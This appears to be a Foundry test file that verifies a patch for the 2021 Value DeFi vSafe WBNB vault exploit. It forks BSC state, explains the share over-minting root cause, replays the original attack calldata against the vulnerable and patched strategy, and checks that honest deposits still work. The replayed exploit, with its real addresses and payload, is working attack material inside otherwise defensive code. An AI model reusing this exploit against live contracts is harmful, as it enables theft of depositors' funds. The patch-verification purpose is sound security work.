// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Value DeFi vSafe WBNB vault (BSC, May 2021).
//
// Root cause: StrategyAlpacaWBNB values its ibBNB position with Alpaca's
// totalToken() / totalSupply(). Inside Alpaca's Vault.work() the loan has already
// left the vault but is not yet booked in vaultDebtVal, so totalToken() is short by
// the whole loan. A deposit into the vSafe vault made from inside work() is priced
// against that understated strategy value and mints too many shares.
//
// The fix (patch/fix.diff): getAlpacaVaultPricePerFullShare() requires Alpaca's
// POSITION_ID to be the idle value uint256(-1), i.e. it refuses to price the ibBNB
// position while a work() call is in progress. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-05-ValueDefi_exp --match-path test/ValueDefi_patch.sol -vv

interface IAlpacaWBNBVault {
    function work(
        uint256 id,
        address worker,
        uint256 principalAmount,
        uint256 loan,
        uint256 maxReturn,
        bytes calldata data
    ) external payable;
    function POSITION_ID() external view returns (uint256);
}

interface IVSafeVault {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balance() external view returns (uint256);
    function getPricePerFullShare() external view returns (uint256);
    function deposit(uint256 _amount, uint256 _min_mint_amount) external returns (uint256);
    function withdraw(uint256 _shares, uint256 _min_output_amount) external returns (uint256);
}

interface IStrategyAlpaca {
    function balanceOf() external view returns (uint256);
    function getAlpacaVaultPricePerFullShare() external view returns (uint256);
}

interface IWBNBLike {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

contract ValueDefiPatchTest is Test {
    IAlpacaWBNBVault constant ALPACA = IAlpacaWBNBVault(0xd7D069493685A581d27824Fc46EdA46B7EfC0063);
    address constant WORKER = 0x7Af938f0EFDD98Dc513109F6A7E85106D26E16c4;
    IVSafeVault constant VSAFE = IVSafeVault(0xD4BBF439d3EAb5155Ca7c0537E583088fB4CFCe8);
    IStrategyAlpaca constant STRATEGY = IStrategyAlpaca(0xb43410A271C71f2FDA2D1ED9C1165e924Be159D9);
    IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    address constant ATTACKER = 0xCB36b1ee0Af68Dce5578a487fF2Da81282512233;

    string constant PATCHED_RUNTIME = "patch/runtime/0xb43410a271c71f2fda2d1ed9c1165e924be159d9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_223_029);
        vm.label(address(ALPACA), "AlpacaIbBNB");
        vm.label(address(VSAFE), "VSafeVaultWBNB");
        vm.label(address(STRATEGY), "StrategyAlpacaWBNB");
        // anvil_state.json stores the attacker EOA with code 0x00 (one byte), so the vault's
        // checkContract() sees a contract and reverts "contract not support" (this is why
        // test/ValueDefi_exp.sol fails offline). On BSC the address is a plain EOA: restore that.
        vm.etch(ATTACKER, "");
    }

    function _applyPatch() internal {
        vm.etch(address(STRATEGY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The DeFiHackLabs attack from test/ValueDefi_exp.sol, unchanged.
    function _attack() internal {
        bytes memory data =
            hex"000000000000000000000000e38ebfe8f314dcad61d5adcb29c1a26f41bed0be00000000000000000000000000000000000000000000000000000000000000400000000000000000000000000000000000000000000000000000000000000060000000000000000000000000bb4cdb9cbd36b01bd1cbaebf2de08d9173bc095c0000000000000000000000004269e4090ff9dfc99d8846eb0d42e67f01c3ac8b0000000000000000000000000000000000000000000000000000000000000000";
        vm.startPrank(ATTACKER, ATTACKER);
        ALPACA.work{value: 1 ether}(
            0, WORKER, 1_000_000_000_000_000_000, 393_652_744_565_353_082_751_500, 1_000_000_000_000_000_000_000_000, data
        );
        vm.stopPrank();
    }

    /// Control: on the original strategy the deposit made inside work() over-mints shares.
    function test_vulnerable_sharesOverMinted() public {
        uint256 ppsBefore = VSAFE.getPricePerFullShare();
        uint256 wbnbBefore = WBNB.balanceOf(ATTACKER);
        _attack();
        uint256 shares = VSAFE.balanceOf(ATTACKER);
        uint256 ppsAfter = VSAFE.getPricePerFullShare();
        uint256 claim = shares * ppsAfter / 1e18; // WBNB the new shares redeem for at the settled price
        emit log_named_decimal_uint("vulnerable: vault price per share before", ppsBefore, 18);
        emit log_named_decimal_uint("vulnerable: WBNB deposited", wbnbBefore - WBNB.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("vulnerable: shares minted", shares, 18);
        emit log_named_decimal_uint("vulnerable: vault price per share after", ppsAfter, 18);
        emit log_named_decimal_uint("vulnerable: WBNB claim of those shares", claim, 18);
        assertEq(shares, 396_169_639_688_580_127_539, "PoC mints 396.17 vSafeWBNB");
        assertGt(claim, (wbnbBefore * 13) / 10, "shares are worth >30% more than the WBNB paid");
    }

    /// Patched: the same attack reverts at the strategy's price read; nothing is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = VSAFE.totalSupply();
        uint256 poolBefore = VSAFE.balance();
        uint256 wbnbBefore = WBNB.balanceOf(ATTACKER);

        // The strategy reverts with "Strategy: Alpaca vault in work()" inside the attacker
        // token's approve() hook; Alpaca's strategy wraps that approve in SafeToken.safeApprove,
        // so the reason that reaches the top is "!safeApprove".
        vm.expectRevert(bytes("!safeApprove"));
        _attack();

        emit log_named_decimal_uint("patched: attacker vSafeWBNB", VSAFE.balanceOf(ATTACKER), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(ATTACKER), 18);
        assertEq(VSAFE.balanceOf(ATTACKER), 0, "no shares minted to the attacker");
        assertEq(VSAFE.totalSupply(), supplyBefore, "vault supply unchanged");
        assertEq(VSAFE.balance(), poolBefore, "vault assets unchanged");
        assertEq(WBNB.balanceOf(ATTACKER), wbnbBefore, "attacker WBNB unchanged");
    }

    /// Patched: outside work() the strategy reports exactly what the original did, and an
    /// honest deposit into the vault is priced at the honest share price.
    function test_patched_honestDepositStillWorks() public {
        assertEq(ALPACA.POSITION_ID(), type(uint256).max, "Alpaca idle at the fork block");
        uint256 origStrategyBal = STRATEGY.balanceOf();
        uint256 origIbPrice = STRATEGY.getAlpacaVaultPricePerFullShare();
        uint256 pps = VSAFE.getPricePerFullShare();
        _applyPatch();
        assertEq(STRATEGY.balanceOf(), origStrategyBal, "same strategy valuation when Alpaca is idle");
        assertEq(STRATEGY.getAlpacaVaultPricePerFullShare(), origIbPrice, "same ibBNB price");
        assertEq(VSAFE.getPricePerFullShare(), pps, "same vault share price");

        address alice = makeAddr("alice");
        uint256 amount = 100 ether;
        deal(address(WBNB), alice, amount);
        uint256 supplyBefore = VSAFE.totalSupply();
        uint256 poolBefore = VSAFE.balance();

        vm.startPrank(alice, alice);
        WBNB.approve(address(VSAFE), amount);
        uint256 shares = VSAFE.deposit(amount, 0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: vault price per share", pps, 18);
        emit log_named_decimal_uint("patched: alice shares for 100 WBNB", shares, 18);
        assertEq(VSAFE.balanceOf(alice), shares);
        assertEq(VSAFE.totalSupply(), supplyBefore + shares);
        assertEq(shares, amount * supplyBefore / poolBefore, "shares = amount * totalSupply / pool, at the honest pool");
        assertApproxEqRel(VSAFE.balance(), poolBefore + amount, 1e12, "the 100 WBNB reached the strategies");
        // The new shares are worth what was paid (no over-issue).
        assertLe(shares * VSAFE.getPricePerFullShare() / 1e18, amount, "no value created for the depositor");
    }

    /// Patched: while Alpaca's work() is in progress (POSITION_ID != uint256(-1)) the
    /// strategy refuses to price ibBNB, so neither the vault price nor a deposit can use
    /// the understated totalToken(). Once Alpaca is idle again, pricing works as before.
    function test_patched_strategyRefusesPricingDuringWork() public {
        _applyPatch();
        bytes32 slot = bytes32(uint256(252)); // Vault.POSITION_ID (after the OZ upgradeable bases)
        assertEq(uint256(vm.load(address(ALPACA), slot)), type(uint256).max, "slot 252 is POSITION_ID");
        uint256 strategyBal = STRATEGY.balanceOf();

        vm.store(address(ALPACA), slot, bytes32(uint256(12_392))); // the attack's position id
        vm.expectRevert(bytes("Strategy: Alpaca vault in work()"));
        STRATEGY.balanceOf();
        vm.expectRevert(bytes("Strategy: Alpaca vault in work()"));
        VSAFE.getPricePerFullShare();

        vm.store(address(ALPACA), slot, bytes32(type(uint256).max));
        assertEq(STRATEGY.balanceOf(), strategyBal, "idle again: same valuation");
    }
}
